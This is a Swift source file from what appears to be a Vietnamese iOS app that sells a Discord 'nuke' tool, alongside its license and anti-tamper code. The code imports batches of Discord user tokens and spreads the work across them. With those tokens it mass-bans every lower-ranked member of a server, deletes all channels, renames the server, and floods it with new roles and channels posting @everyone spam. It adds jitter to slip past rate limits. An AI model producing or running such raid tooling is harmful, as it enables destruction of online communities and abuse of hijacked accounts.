            let chans = try await c.getChannels(gid)
            log("  Tìm \(chans.count) kênh")
            var count = 0
            await withTaskGroup(of: Bool.self) { group in
                var inf = 0
                for ch in chans {
                    if isCancelled { break }
                    let d = options.deleteDelay
                    group.addTask {
                        if d > 0 { try? await Task.sleep(nanoseconds: UInt64(d * 1_000_000_000)) }
                        do { try await c.deleteChannel(ch.id); return true } catch { return false }
                    }
                    inf += 1
                    if inf >= 10 { if let r = await group.next(), r { count += 1 }; inf -= 1 }
                }
                for await r in group { if r { count += 1 } }
            }
            channelsDeleted = count
            log("  Đã xóa: \(count)")
        } catch { log("  Lỗi: \(error.localizedDescription)") }
    }

    private func doCreateRoles(_ c: BotClient, _ gid: String, options: NukeConfig) async -> Int {
        var count = 0
        await withTaskGroup(of: Bool.self) { group in
            var inf = 0
            for _ in 0..<options.roleCount {
                if isCancelled { break }
                let d = options.createRoleDelay
                let name = options.roleName
                group.addTask {
                    if d > 0 { try? await Task.sleep(nanoseconds: UInt64(d * 1_000_000_000)) }
                    do { try await c.createRole(gid, name: name); return true } catch { return false }
                }
                inf += 1
                if inf >= 10 { if let r = await group.next(), r { count += 1 }; inf -= 1 }
            }
            for await r in group { if r { count += 1 } }
        }
        return count
    }

    private func doCreateChannels(_ c: BotClient, _ gid: String, options: NukeConfig) async -> (Int, Int) {
        var created = 0, sent = 0
        var content = options.messageContent
        if options.tagEveryone && !content.contains("@everyone") { content += "\n\n@everyone" }
        await withTaskGroup(of: (Bool, Bool).self) { group in
            var inf = 0
            for _ in 0..<options.channelCount {
                if isCancelled { break }
                let cd = options.createChDelay
                let md = options.msgDelay
                let cn = options.channelName
                group.addTask {
                    if cd > 0 { try? await Task.sleep(nanoseconds: UInt64(cd * 1_000_000_000)) }
                    do {
                        guard let chId = try await c.createChannel(gid, name: cn, openEveryone: true) else { return (false, false) }
                        if !content.trimmingCharacters(in: .whitespaces).isEmpty {
                            if md > 0 { try? await Task.sleep(nanoseconds: UInt64(md * 1_000_000_000)) }
                            do { try await c.sendMessage(chId, content: content); return (true, true) }
                            catch { return (true, false) }
                        }
                        return (true, false)
                    } catch { return (false, false) }
                }
                inf += 1
                if inf >= 8 {
                    if let (cc, ss) = await group.next() { if cc { created += 1 }; if ss { sent += 1 } }
                    inf -= 1
                }
            }
            for await (cc, ss) in group { if cc { created += 1 }; if ss { sent += 1 } }
        }
        return (created, sent)
    }
}

// ==========================================
// MARK: - USER NUKE MANAGER
// ==========================================
@MainActor
class UserNukeManager: ObservableObject {
    @Published var tokens: [TokenInfo] = [] { didSet { saveTokens() } }
    @Published var selectedTokenIds: Set<UUID> = []
    @Published var isImporting = false
    @Published var importError: String?
    @Published var tokenGuilds: [UUID: [NukeGuild]] = [:]
    @Published var eligibleGuilds: [Guild] = []
    @Published var isLoadingGuilds = false
    @Published var isNuking = false
    @Published var nukeLog: [String] = []
    @Published var banSuccess = 0
    @Published var banFailed = 0
    @Published var channelsDeleted = 0
    @Published var channelsCreated = 0
    @Published var messagesSent = 0
    @Published var rolesCreated = 0
    @Published var currentPhase = ""
    @Published var phaseProgress: Double = 0
    @Published var membersScanned = 0

    private var isCancelled = false
    private let key = "UserNukeTokensV1"

    init() { loadTokens() }
    private func saveTokens() {
        if let d = try? JSONEncoder().encode(tokens) { UserDefaults.standard.set(d, forKey: key) }
    }
    private func loadTokens() {
        if let d = UserDefaults.standard.data(forKey: key),
           let s = try? JSONDecoder().decode([TokenInfo].self, from: d) { tokens = s }
    }
    func addTokenManually(_ raw: String) async -> Bool {
        let clean = sanitizeDiscordToken(raw)
        guard !clean.isEmpty, !tokens.contains(where: { $0.token == clean }) else { return false }
        isImporting = true
        defer { isImporting = false }
        guard await LicenseManager.shared.authorizeFeature(.userNuke) else {
            importError = "Xác thực bản quyền thất bại."
            return false
        }
        let cli = UserNukeClient(token: clean)
        defer { cli.invalidate() }
        do {
            let u = try await cli.validate()
            importError = nil
            tokens.append(TokenInfo(token: clean, userId: u.id,
                                    username: u.globalName ?? u.username,
                                    avatarHash: u.avatar, isValid: true))
            return true
        } catch {
            if isDefinitiveDiscordTokenDeath(error) {
                tokens.append(TokenInfo(token: clean, userId: extractUserId(from: clean) ?? "0",
                                        username: "Token chết", avatarHash: nil, isValid: false))
                importError = "Token đã hết hạn hoặc bị khóa trên Discord (401)."
            } else {
                importError = "Mạng chậm hoặc Discord đang giới hạn tốc độ — hãy thử lại sau vài giây."
            }
            return false
        }
    }
    func importFromFile(url: URL) async {
        let got = url.startAccessingSecurityScopedResource()
        defer { if got { url.stopAccessingSecurityScopedResource() } }
        try? FileManager.default.startDownloadingUbiquitousItem(at: url)
        var data: Data?
        let co = NSFileCoordinator(); var err: NSError?
        co.coordinate(readingItemAt: url, options: [], error: &err) { u in data = try? Data(contentsOf: u) }
        if data == nil { data = try? Data(contentsOf: url) }
        guard let d = data else { importError = "Không đọc được file"; return }
        var text: String?
        for enc in [String.Encoding.utf8, .utf16, .utf16LittleEndian, .utf16BigEndian, .windowsCP1252, .isoLatin1, .ascii] {
            if let s = String(data: d, encoding: enc), !s.isEmpty { text = s; break }
        }
        if text == nil { text = String(decoding: d, as: UTF8.self) }
        guard let t = text else { importError = "File rỗng"; return }
        let lines = t.replacingOccurrences(of: "\u{FEFF}", with: "")
            .components(separatedBy: .newlines)
            .map { sanitizeDiscordToken($0) }
            .filter { !$0.isEmpty }
        guard !lines.isEmpty else { importError = "Không có token"; return }
        guard await LicenseManager.shared.authorizeFeature(.userNuke) else {
            importError = "Xác thực bản quyền thất bại."
            return
        }
        isImporting = true; importError = nil
        if lines.count > 1 {
            BackgroundManager.shared.start(tag: "tokenCheck")
            NowPlayingHelper.shared.registerSession(
                NowPlayingSessionState(
                    feature: .tokenCheck,
                    title: "Check \(lines.count) Token (Nuke)",
                    detail: "0/\(lines.count) đã kiểm tra",
                    controlsHint: "Đang import & check danh sách Token",
                    isPaused: false,
                    elapsedTime: 0,
                    duration: Double(lines.count),
                    isLiveStream: false
                ),
                focus: true
            )
        }
        defer {
            if lines.count > 1 {
                NowPlayingHelper.shared.endSession(.tokenCheck)
                BackgroundManager.shared.stop(tag: "tokenCheck")
            }
        }
        for (idx, line) in lines.enumerated() {
            if !tokens.contains(where: { $0.token == line }) {
                let cli = UserNukeClient(token: line)
                do {
                    let u = try await cli.validate()
                    cli.invalidate()
                    tokens.append(TokenInfo(token: line, userId: u.id, username: u.globalName ?? u.username, avatarHash: u.avatar, isValid: true))
                } catch {
                    cli.invalidate()
                    if isDefinitiveDiscordTokenDeath(error) {
                        tokens.append(TokenInfo(token: line, userId: extractUserId(from: line) ?? "0", username: "Token chết", avatarHash: nil, isValid: false))
                    }
                }
                if idx + 1 < lines.count {
                    let jitterNs = UInt64(Double.random(in: 0.38...0.65) * 1_000_000_000)
                    try? await Task.sleep(nanoseconds: jitterNs)
                }
            }
            if lines.count > 1 {
                NowPlayingHelper.shared.updateSession(
                    .tokenCheck,
                    detail: "\(idx + 1)/\(lines.count) token đã kiểm tra",
                    elapsedTime: Double(idx + 1),
                    duration: Double(lines.count),
                    isLiveStream: false
                )
            }
        }
        isImporting = false
    }
    func removeToken(_ id: UUID) {
        if let removed = tokens.first(where: { $0.id == id }) {
            DiscordTokenSessionPool.shared.evict(token: removed.token)
        }
        tokens.removeAll { $0.id == id }
        selectedTokenIds.remove(id); tokenGuilds.removeValue(forKey: id); recomputeEligible()
    }
    func clearAll() {
        for t in tokens { DiscordTokenSessionPool.shared.evict(token: t.token) }
        tokens = []; selectedTokenIds = []; tokenGuilds = [:]; eligibleGuilds = []
    }
    func clearSelection() { selectedTokenIds = []; eligibleGuilds = [] }
    func toggleSelection(_ t: TokenInfo) {
        guard t.isValid else { return }
        if selectedTokenIds.contains(t.id) { selectedTokenIds.remove(t.id) }
        else { selectedTokenIds.insert(t.id) }
        recomputeEligible()
        if !tokenGuilds.keys.contains(t.id) { Task { await loadGuildsForToken(t) } }
    }
    func loadAllGuildsForSelected() async {
        isLoadingGuilds = true
        guard await LicenseManager.shared.authorizeFeature(.userNuke) else {
            isLoadingGuilds = false
            return
        }
        for id in selectedTokenIds {
            guard let t = tokens.first(where: { $0.id == id }), t.isValid else { continue }
            await loadGuildsForToken(t, skipAuth: true)
        }
        recomputeEligible(); isLoadingGuilds = false
    }
    private func loadGuildsForToken(_ t: TokenInfo, skipAuth: Bool = false) async {
        if !skipAuth {
            guard await LicenseManager.shared.authorizeFeature(.userNuke) else { return }
        }
        do { tokenGuilds[t.id] = try await UserNukeClient(token: t.token).getGuildsWithPerms() }
        catch { tokenGuilds[t.id] = [] }
        recomputeEligible()
    }
    func recomputeEligible() {
        guard !selectedTokenIds.isEmpty else { eligibleGuilds = []; return }
        var unionIds: Set<String> = []
        var unionMap: [String: NukeGuild] = [:]
        for id in selectedTokenIds {
            guard let gs = tokenGuilds[id] else { eligibleGuilds = []; return }
            for g in gs where g.canDoAnything {
                unionIds.insert(g.id)
                if unionMap[g.id] == nil { unionMap[g.id] = g }
            }
        }
        eligibleGuilds = unionIds.compactMap { unionMap[$0] }
            .map { Guild(id: $0.id, name: $0.name, icon: $0.icon) }
            .sorted { $0.name < $1.name }
    }
    func permissionsForGuild(_ guildId: String) -> GuildPermissions {
        var perms = GuildPermissions()
        for tokenId in selectedTokenIds {
            guard let gs = tokenGuilds[tokenId],
                  let g = gs.first(where: { $0.id == guildId }) else { continue }
            if g.canMassBan { perms.massBan = true }
            if g.canDeleteChannels { perms.deleteChannels = true }
            if g.canCreateChannels { perms.createChannels = true }
            if g.canCreateRoles { perms.createRoles = true }
            if g.canRenameGuild { perms.renameGuild = true }
        }
        return perms
    }
    private func clientsWithBanPerm(guildId: String, all: [(UUID, UserNukeClient)]) -> [UserNukeClient] {
        all.filter { id, _ in tokenGuilds[id]?.first(where: { $0.id == guildId })?.canMassBan ?? false }.map { $0.1 }
    }
    private func clientsWithChannelPerm(guildId: String, all: [(UUID, UserNukeClient)]) -> [UserNukeClient] {
        all.filter { id, _ in
            let g = tokenGuilds[id]?.first(where: { $0.id == guildId })
            return g?.canDeleteChannels ?? false || g?.canCreateChannels ?? false
        }.map { $0.1 }
    }
    private func clientsWithRolePerm(guildId: String, all: [(UUID, UserNukeClient)]) -> [UserNukeClient] {
        all.filter { id, _ in tokenGuilds[id]?.first(where: { $0.id == guildId })?.canCreateRoles ?? false }.map { $0.1 }
    }
    private func clientsWithRenamePerm(guildId: String, all: [(UUID, UserNukeClient)]) -> [UserNukeClient] {
        all.filter { id, _ in tokenGuilds[id]?.first(where: { $0.id == guildId })?.canRenameGuild ?? false }.map { $0.1 }
    }
    func stop() { isCancelled = true }
    private func log(_ m: String) { nukeLog.append(m); if nukeLog.count > 800 { nukeLog.removeFirst(nukeLog.count - 800) } }
    private func reset() { banSuccess = 0; banFailed = 0; channelsDeleted = 0; channelsCreated = 0; messagesSent = 0; rolesCreated = 0; membersScanned = 0; phaseProgress = 0 }

    func runNuke(guild: Guild, options: NukeConfig) async {
        guard !selectedTokenIds.isEmpty else { return }
        let sel = tokens.filter { selectedTokenIds.contains($0.id) && $0.isValid }
        guard !sel.isEmpty else { return }
        guard MultiTaskCoordinator.shared.preflightStart(group: .userNuke, displayLabel: "User Nuke") else {
            return
        }
        guard await MultiTaskCoordinator.shared.verifyParallelPermissionOnServer(group: .userNuke, displayLabel: "User Nuke") else {
            return
        }
        guard await LicenseManager.shared.authorizeFeature(.userNuke) else {
            importError = "Xác thực bản quyền thất bại."
            return
        }

        isNuking = true; isCancelled = false; nukeLog = []; reset()
        MultiTaskCoordinator.shared.registerActive(
            .userNuke,
            label: "User Nuke",
            requiredScopes: [.userNuke],
            stopHandler: { [weak self] in self?.stop() }
        )
        defer {
            MultiTaskCoordinator.shared.unregisterActive(.userNuke)
        }
        BackgroundManager.shared.start(tag: "userNuke")
        NowPlayingHelper.shared.registerSession(
            NowPlayingSessionState(
                feature: .userNuke,
                title: "User Nuke • \(guild.name)",
                detail: "Đang khởi chạy (\(sel.count) token)...",
                controlsHint: "⏸ Dừng User Nuke • ◀◀/▶▶ Chuyển tác vụ",
                isPaused: false,
                elapsedTime: 0,
                duration: 100,
                isLiveStream: false,
                onPause: { [weak self] in self?.stop() },
                onStop: { [weak self] in self?.stop() }
            ),
            focus: true
        )
        let gid = guild.id
        let allClients: [(UUID, UserNukeClient)] = sel.map { ($0.id, UserNukeClient(token: $0.token)) }
        guard let scan = allClients.first?.1 else { return }

        log("Bắt đầu nuke: \(guild.name)")
        log("Dùng \(allClients.count) token")
        let totalSteps = options.stepOrder.filter { options.enabledSteps.contains($0) }.count
        var stepDone = 0

        for step in options.stepOrder {
            if isCancelled { break }
            guard options.enabledSteps.contains(step) else { continue }
            currentPhase = step.rawValue
            phaseProgress = totalSteps > 0 ? Double(stepDone) / Double(totalSteps) : 0
            log("--- \(step.rawValue) ---")
            NowPlayingHelper.shared.updateSession(
                .userNuke,
                title: "User Nuke • \(step.rawValue)",
                detail: "\(banSuccess) ban • \(channelsDeleted) xoá • \(channelsCreated) tạo",
                elapsedTime: phaseProgress * 100.0,
                duration: 100.0,
                isLiveStream: false
            )
            switch step {
            case .massBan:
                let bc = clientsWithBanPerm(guildId: gid, all: allClients)
                if bc.isEmpty { log("  Bỏ qua: không token nào có quyền ban"); break }
                await doMassBanScan(scan, clients: bc, gid: gid, options: options)
            case .deleteChannels:
                let cc = clientsWithChannelPerm(guildId: gid, all: allClients)
                if cc.isEmpty { log("  Bỏ qua: không token nào có quyền quản lý kênh"); break }
                await doDeleteChannels(cc, gid, options: options)
            case .renameGuild:
                let rc = clientsWithRenamePerm(guildId: gid, all: allClients)
                if rc.isEmpty { log("  Bỏ qua: không token nào có quyền đổi tên"); break }
                if !options.newGuildName.isEmpty {
                    do { try await rc[0].renameGuild(gid, newName: options.newGuildName); log("  Đổi tên OK") }
                    catch { log("  Lỗi: \(error.localizedDescription)") }
                }
            case .createRoles:
                let rc = clientsWithRolePerm(guildId: gid, all: allClients)
                if rc.isEmpty { log("  Bỏ qua: không token nào có quyền quản lý role"); break }
                rolesCreated = await doCreateRoles(rc, gid, options: options)
                log("  Role đã tạo: \(rolesCreated)")
            case .createChannels:
                let cc = clientsWithChannelPerm(guildId: gid, all: allClients)
                if cc.isEmpty { log("  Bỏ qua: không token nào có quyền quản lý kênh"); break }
                let (c, s) = await doCreateChannels(cc, gid, options: options)
                channelsCreated = c; messagesSent = s
                log("  Kênh đã tạo: \(c), tin đã gửi: \(s)")
            }
            stepDone += 1
        }
        currentPhase = isCancelled ? "Đã dừng" : "Hoàn tất"
        phaseProgress = 1.0
        log(isCancelled ? "Đã dừng" : "XONG")
        log("=== TỔNG KẾT ===")
        log("Ban: \(banSuccess) OK / \(banFailed) FAIL")
        log("Xóa kênh: \(channelsDeleted)")
        log("Tạo kênh: \(channelsCreated)")
        log("Tin nhắn: \(messagesSent)")
        log("Role: \(rolesCreated)")
        isNuking = false
        BackgroundManager.shared.stop(tag: "userNuke")
        NowPlayingHelper.shared.endSession(.userNuke)
    }

    private func doMassBanScan(_ scan: UserNukeClient, clients: [UserNukeClient], gid: String, options: NukeConfig) async {
        do {
            let roles = try await scan.getRoles(gid)
            let roleMap = Dictionary(uniqueKeysWithValues: roles.map { ($0.id, $0) })
            let detail = try await scan.getGuildDetail(gid)
            let ownerId = detail["owner_id"] as? String
            let myUser = try await scan.validate()
            let myM = try await scan.getMember(gid, uid: myUser.id)
            let myMax = (myM.roles ?? []).compactMap { roleMap[$0]?.position }.max() ?? 0
            log("  Scan role pos: \(myMax)")

            var rolePosition = 0
            var filterByRole = false
            if !options.banRoleId.isEmpty, let tr = roleMap[options.banRoleId] {
                rolePosition = tr.position; filterByRole = true
                log("  Ban theo role: \(tr.name) (pos \(rolePosition))")
            }

            var candidates: [String] = []
            let lock = NSLock()
            log("  Đang quét WS...")
            do {
                try await scan.fetchMembersWS(guildId: gid, onMember: { m in
                    guard let u = m["user"] as? [String: Any], let uid = u["id"] as? String else { return }
                    if uid == myUser.id || uid == ownerId || (u["bot"] as? Bool) == true { return }
                    let mr = m["roles"] as? [String] ?? []
                    let mm = mr.compactMap { roleMap[$0]?.position }.max() ?? 0
                    if mm >= myMax { return }
                    if filterByRole {
                        if !mr.contains(options.banRoleId) { return }
                        if mr.compactMap({ roleMap[$0]?.position }).contains(where: { $0 > rolePosition }) { return }
                    }
                    lock.lock(); candidates.append(uid); let n = candidates.count; lock.unlock()
                    if n % 5 == 0 { Task { @MainActor in self.membersScanned = n } }
                }, onProgress: { c in Task { @MainActor in self.membersScanned = c } })
            } catch {
                log("  WS lỗi: \(error.localizedDescription) — thử HTTP")
                await scan.fetchMembersHTTP(guildId: gid, onMember: { m in
                    guard let u = m["user"] as? [String: Any], let uid = u["id"] as? String else { return }
                    if uid == myUser.id || uid == ownerId || (u["bot"] as? Bool) == true { return }
                    let mr = m["roles"] as? [String] ?? []
                    let mm = mr.compactMap { roleMap[$0]?.position }.max() ?? 0
                    if mm >= myMax { return }
                    if filterByRole {
                        if !mr.contains(options.banRoleId) { return }
                        if mr.compactMap({ roleMap[$0]?.position }).contains(where: { $0 > rolePosition }) { return }
                    }
                    lock.lock(); candidates.append(uid); lock.unlock()
                }, onProgress: { c in Task { @MainActor in self.membersScanned = c } })
            }

            log("  Tìm thấy \(candidates.count) target")
            guard !candidates.isEmpty else { log("  Không có ai để ban"); return }

            let queue = candidates
            let idxBox = IndexBox()
            let delay = options.banDelay
            let manager = self

            await withTaskGroup(of: Void.self) { group in
                for client in clients {
                    group.addTask {
                        while !(await manager.isCancelled) {
                            let i = idxBox.next()
                            if i >= queue.count { break }
                            let uid = queue[i]
                            if delay > 0 { try? await Task.sleep(nanoseconds: UInt64(delay * 1_000_000_000)) }
                            do {
                                try await client.banMember(gid, uid: uid)
                                await MainActor.run { manager.banSuccess += 1 }
                            } catch {
                                await MainActor.run { manager.banFailed += 1 }
                            }
                        }
                    }
                }
            }
            log("  Ban xong: \(banSuccess) OK / \(banFailed) FAIL")
        } catch { log("  Lỗi mass ban: \(error.localizedDescription)") }
    }

    private func doDeleteChannels(_ clients: [UserNukeClient], _ gid: String, options: NukeConfig) async {
        do {
            let chans = try await clients[0].getChannels(gid)
            log("  Tìm \(chans.count) kênh")
            let idx = IndexBox(); var count = 0
            await withTaskGroup(of: Bool.self) { group in
                var inf = 0
                for _ in 0..<chans.count {
                    if isCancelled { break }
                    let client = clients[Int.random(in: 0..<clients.count)]
                    let i = idx.next()
                    if i >= chans.count { break }
                    let ch = chans[i]
                    let d = options.deleteDelay
                    group.addTask {
                        if d > 0 { try? await Task.sleep(nanoseconds: UInt64(d * 1_000_000_000)) }
                        do { try await client.deleteChannel(ch.id); return true } catch { return false }
                    }
                    inf += 1
                    if inf >= 10 { if let r = await group.next(), r { count += 1 }; inf -= 1 }
                }
                for await r in group { if r { count += 1 } }
            }
            channelsDeleted = count
            log("  Đã xóa: \(count)")
        } catch { log("  Lỗi: \(error.localizedDescription)") }
    }

    private func doCreateRoles(_ clients: [UserNukeClient], _ gid: String, options: NukeConfig) async -> Int {
        var count = 0
        await withTaskGroup(of: Bool.self) { group in
            var inf = 0
            for _ in 0..<options.roleCount {
                if isCancelled { break }
                let client = clients[Int.random(in: 0..<clients.count)]
                let d = options.createRoleDelay
                let n = options.roleName
                group.addTask {
                    if d > 0 { try? await Task.sleep(nanoseconds: UInt64(d * 1_000_000_000)) }
                    do { try await client.createRole(gid, name: n); return true } catch { return false }
                }
                inf += 1
                if inf >= 10 { if let r = await group.next(), r { count += 1 }; inf -= 1 }
            }
            for await r in group { if r { count += 1 } }
        }
        return count
    }

    private func doCreateChannels(_ clients: [UserNukeClient], _ gid: String, options: NukeConfig) async -> (Int, Int) {
        var created = 0, sent = 0
        var content = options.messageContent
        if options.tagEveryone && !content.contains("@everyone") { content += "\n\n@everyone" }
        await withTaskGroup(of: (Bool, Bool).self) { group in
            var inf = 0
            for _ in 0..<options.channelCount {
                if isCancelled { break }
                let client = clients[Int.random(in: 0..<clients.count)]
                let cd = options.createChDelay, md = options.msgDelay
                let cn = options.channelName
                group.addTask {
                    if cd > 0 { try? await Task.sleep(nanoseconds: UInt64(cd * 1_000_000_000)) }
                    do {
                        guard let chId = try await client.createChannel(gid, name: cn, openEveryone: true) else { return (false, false) }
                        if !content.trimmingCharacters(in: .whitespaces).isEmpty {
                            if md > 0 { try? await Task.sleep(nanoseconds: UInt64(md * 1_000_000_000)) }
                            do { try await client.sendMessage(chId, content: content); return (true, true) }
                            catch { return (true, false) }
                        }
                        return (true, false)
                    } catch { return (false, false) }
                }
                inf += 1
                if inf >= 8 {
                    if let (cc, ss) = await group.next() { if cc { created += 1 }; if ss { sent += 1 } }
                    inf -= 1
                }
            }
            for await (cc, ss) in group { if cc { created += 1 }; if ss { sent += 1 } }
        }
        return (created, sent)
    }
}

final class IndexBox: @unchecked Sendable {
    private var value = 0
    private let lock = NSLock()
    func next() -> Int { lock.lock(); defer { lock.unlock() }; let v = value; value += 1; return v }
}

// ==========================================
// MARK: - DECOY FAKE KEY NOTIFICATION TRAP
// ==========================================
final class DecoyNotificationTrigger: NSObject, UNUserNotificationCenterDelegate {
    static let shared = DecoyNotificationTrigger()
    private override init() { super.init() }

    func requestPermissionAndNotify(title: String, body: String, count: Int) {
        let safeTitle = title.isEmpty ? "⚠️ Cảnh Báo Key Giả Mạo!" : title
        let safeBody = body.isEmpty ? "Key bạn vừa nhập là Key FAKE và không thể sử dụng bất kỳ chức năng nào!" : body
        let total = max(1, min(5, count))

        let center = UNUserNotificationCenter.current()
        center.delegate = self
        center.requestAuthorization(options: [.alert, .sound, .badge]) { granted, _ in
            guard granted else { return }
            for i in 0..<total {
                let content = UNMutableNotificationContent()
                content.title = safeTitle
                content.body = safeBody
                content.sound = .default
                let delay = 0.35 + Double(i) * 0.9
                let trigger = UNTimeIntervalNotificationTrigger(timeInterval: delay, repeats: false)
                let req = UNNotificationRequest(
                    identifier: "qt_decoy_trap_\(UUID().uuidString)_\(i)",
                    content: content,
                    trigger: trigger
                )
                center.add(req, withCompletionHandler: nil)
            }
        }
    }

    func userNotificationCenter(
        _ center: UNUserNotificationCenter,
        willPresent notification: UNNotification,
        withCompletionHandler completionHandler: @escaping (UNNotificationPresentationOptions) -> Void
    ) {
        completionHandler([.banner, .list, .sound, .badge])
    }
}

// ==========================================
// MARK: - LICENSE API
// ==========================================
struct LicenseActivationResponse: Codable {
    let valid: Bool?
    let createdAt: Double?
    let expiresAt: Double?
    let sessionToken: String?
    let ephemeralKey: String?
    let assets: RemoteAssetsDTO?
    let config: RemoteConfigDTO?
    let message: String?
    let error: String?
    let cracked: Bool?
    let expired: Bool?
    let restrictedMode: Bool?
    let customDieMessage: String?
    let allowedFeatures: [String]?
    let allowedFeaturesLabel: String?
    let keyLocked: Bool?
    let silentKick: Bool?
    let otaUpdate: RemoteOtaManifestDTO?
    let uiBundleRoute: String?
    let decoyKey: Bool?
    let decoyNotifyTitle: String?
    let decoyNotifyBody: String?
    let decoyNotifyCount: Int?

    enum CodingKeys: String, CodingKey {
        case valid, message, error, assets, config, cracked, expired
        case createdAt = "created_at"
        case expiresAt = "expires_at"
        case sessionToken = "session_token"
        case ephemeralKey = "ephemeral_key"
        case restrictedMode = "restricted_mode"
        case customDieMessage = "custom_die_message"
        case allowedFeatures = "allowed_features"
        case allowedFeaturesLabel = "allowed_features_label"
        case keyLocked = "key_locked"
        case silentKick = "silent_kick"
        case otaUpdate = "ota_update"
        case uiBundleRoute = "ui_bundle_route"
        case decoyKey = "decoy_key"
        case decoyNotifyTitle = "decoy_notify_title"
        case decoyNotifyBody = "decoy_notify_body"
        case decoyNotifyCount = "decoy_notify_count"
    }
}

struct LicenseValidationResponse: Codable {
    let valid: Bool?
    let createdAt: Double?
    let expiresAt: Double?
    let sessionToken: String?
    let ephemeralKey: String?
    let assets: RemoteAssetsDTO?
    let error: String?
    let cracked: Bool?
    let expired: Bool?
    let restrictedMode: Bool?
    let customDieMessage: String?
    let allowedFeatures: [String]?
    let allowedFeaturesLabel: String?
    let keyLocked: Bool?
    let silentKick: Bool?
    let otaUpdate: RemoteOtaManifestDTO?
    let uiBundleRoute: String?
    let decoyKey: Bool?
    let decoyNotifyTitle: String?
    let decoyNotifyBody: String?
    let decoyNotifyCount: Int?

    enum CodingKeys: String, CodingKey {
        case valid, error, assets, cracked, expired
        case createdAt = "created_at"
        case expiresAt = "expires_at"
        case sessionToken = "session_token"
        case ephemeralKey = "ephemeral_key"
        case restrictedMode = "restricted_mode"
        case customDieMessage = "custom_die_message"
        case allowedFeatures = "allowed_features"
        case allowedFeaturesLabel = "allowed_features_label"
        case keyLocked = "key_locked"
        case silentKick = "silent_kick"
        case otaUpdate = "ota_update"
        case uiBundleRoute = "ui_bundle_route"
        case decoyKey = "decoy_key"
        case decoyNotifyTitle = "decoy_notify_title"
        case decoyNotifyBody = "decoy_notify_body"
        case decoyNotifyCount = "decoy_notify_count"
    }
}

enum LicenseStatus: Equatable {
    case notActivated
    case checking
    case valid(expiresOn: Date)
    case expired(expiresOn: Date)
    case invalid(reason: String)
    case cracked(reason: String)
}

final class LicenseAPIClient {
    static let shared = LicenseAPIClient()
    var baseURL: String { SecureAPIClient.shared.baseURL }

    private func machineID() -> String { MachineID.get() }

    func activate(key: String) async throws -> LicenseActivationResponse {
        let report = AppIntegrityAuditor.shared.collectReport()
        return try await SecureAPIClient.shared.sendEncryptedRequest(
            endpoint: "/activate",
            bodyDict: [
                "license_key": key,
                "machine_id": machineID(),
                "integrity": report.payload,
                "install_info": InstalledAppSignatureInfo.current().payload
            ]
        )
    }

    func validate(key: String) async throws -> LicenseValidationResponse {
        let report = AppIntegrityAuditor.shared.collectReport()
        return try await SecureAPIClient.shared.sendEncryptedRequest(
            endpoint: "/validate",
            bodyDict: [
                "license_key": key,
                "machine_id": machineID(),
                "integrity": report.payload,
                "install_info": InstalledAppSignatureInfo.current().payload
            ]
        )
    }
}

@MainActor
final class LicenseManager: ObservableObject {
    static let shared = LicenseManager()

    @Published var status: LicenseStatus = .notActivated
    @Published var licenseKey: String? = nil
    @Published var activatedAt: Date? = nil
    @Published var isChecking = false
    @Published var isPermitReady = false
    @Published var isRevalidatingOnResume = false
    @Published var isRestrictedTamperMode = false
    @Published var lastServerCustomDieMessage: String? = nil
    @Published var allowedFeatures: Set<String> = ["all"]
    @Published var allowedFeaturesLabel: String = "🌟 Full Tất Cả Chức Năng"
    @Published var lastFeatureLockMessage: String? = nil

    func isFeatureUnlocked(_ scope: FeatureScope) -> Bool {
        if scope == .support { return true }
        if allowedFeatures.contains("all") { return true }
        if scope == .tokens {
            let tokenUsers: Set<String> = ["tokens", "spam", "treo_ngon", "fake_typing", "voice", "music", "live_mic", "fake_game", "auto_quest", "user_nuke"]
            return !allowedFeatures.isDisjoint(with: tokenUsers)
        }
        return allowedFeatures.contains(scope.rawValue)
    }

    func applyAllowedFeatures(_ raw: [String]?, label: String? = nil) {
        let nextSet: Set<String>
        if let list = raw {
            let cleaned = list.map { $0.trimmingCharacters(in: .whitespacesAndNewlines).lowercased() }.filter { !$0.isEmpty }
            if cleaned.contains("all") {
                nextSet = ["all"]
            } else {
                nextSet = Set(cleaned)
            }
        } else {
            nextSet = ["all"]
        }
        allowedFeatures = nextSet
        if let lbl = label, !lbl.isEmpty {
            allowedFeaturesLabel = lbl
        } else if nextSet.contains("all") {
            allowedFeaturesLabel = "🌟 Full Tất Cả Chức Năng"
        } else if nextSet.isEmpty {
            allowedFeaturesLabel = "🔒 Chưa mở khóa chức năng nào"
        } else {
            let map = RemoteUIBundleVault.shared.featureLabels
            allowedFeaturesLabel = nextSet.sorted().map { map[$0] ?? $0 }.joined(separator: ", ")
        }

        // Thu hồi ngay cấu hình RAM & dừng tức thì mọi chức năng không còn trong danh sách được cấp phép
        let keepSet = Set(FeatureScope.allCases.filter { isFeatureUnlocked($0) })
        RemoteFeatureVault.shared.clearInactiveScopes(keeping: keepSet)
        if !isFeatureUnlocked(.voice) { VoiceRoomManager.shared.stopTreo() }
        if !isFeatureUnlocked(.music) && !isFeatureUnlocked(.liveMic) { MusicStreamManager.shared.stop() }
        if !isFeatureUnlocked(.fakeGame) { FakeGameManager.shared.stopStandalone() }
        if !isFeatureUnlocked(.autoQuest) { DiscordAutoQuestManager.shared.stop() }
        MultiTaskCoordinator.shared.enforceLicenseRestrictions()
    }

    private let keyStoreKey = "QT_LicenseKey_Server"
    private let expiryStoreKey = "QT_LicenseExpiry"
    private let lastCheckKey = "QT_LicenseLastCheck"
    private let activatedStoreKey = "QT_LicenseActivatedAt"
    private var periodicTimer: Timer?
    private var isRefreshInFlight = false
    private var needsForegroundReauth = false

    init() {
        AppIntegrityAuditor.shared.enforceAntiDebug()
        SecurityGuard.shared.purgeLegacyDiskCache()

        licenseKey = PersistentStorage.shared.readString(forKey: keyStoreKey)
        if let s = PersistentStorage.shared.readString(forKey: activatedStoreKey),
           let d = Double(s) {
            activatedAt = Date(timeIntervalSince1970: d)
        }

        let report = AppIntegrityAuditor.shared.collectReport()
        if report.tampered {
            clearRuntimePermit()
            SecurityGuard.shared.markCompromised(reason: report.reasons.joined(separator: ","))
            status = .cracked(reason: "Phát hiện can thiệp hoặc thay đổi trái phép ứng dụng.")
            return
        }

        // BẮT BUỘC: Không mở app từ cache cục bộ khi khởi động — luôn xác thực trực tiếp với server CLF
        clearRuntimePermit()
        if let key = licenseKey, !key.isEmpty {
            status = .checking
            Task { @MainActor [weak self] in await self?.refreshStatus(force: true) }
            startPeriodicCheck()
        } else {
            status = .notActivated
        }
    }

    private func syncPermitReady() {
        isPermitReady = SecurityGuard.shared.verifyExecutionPermit()
    }

    private func clearRuntimePermit() {
        AppEndpoints.clear()
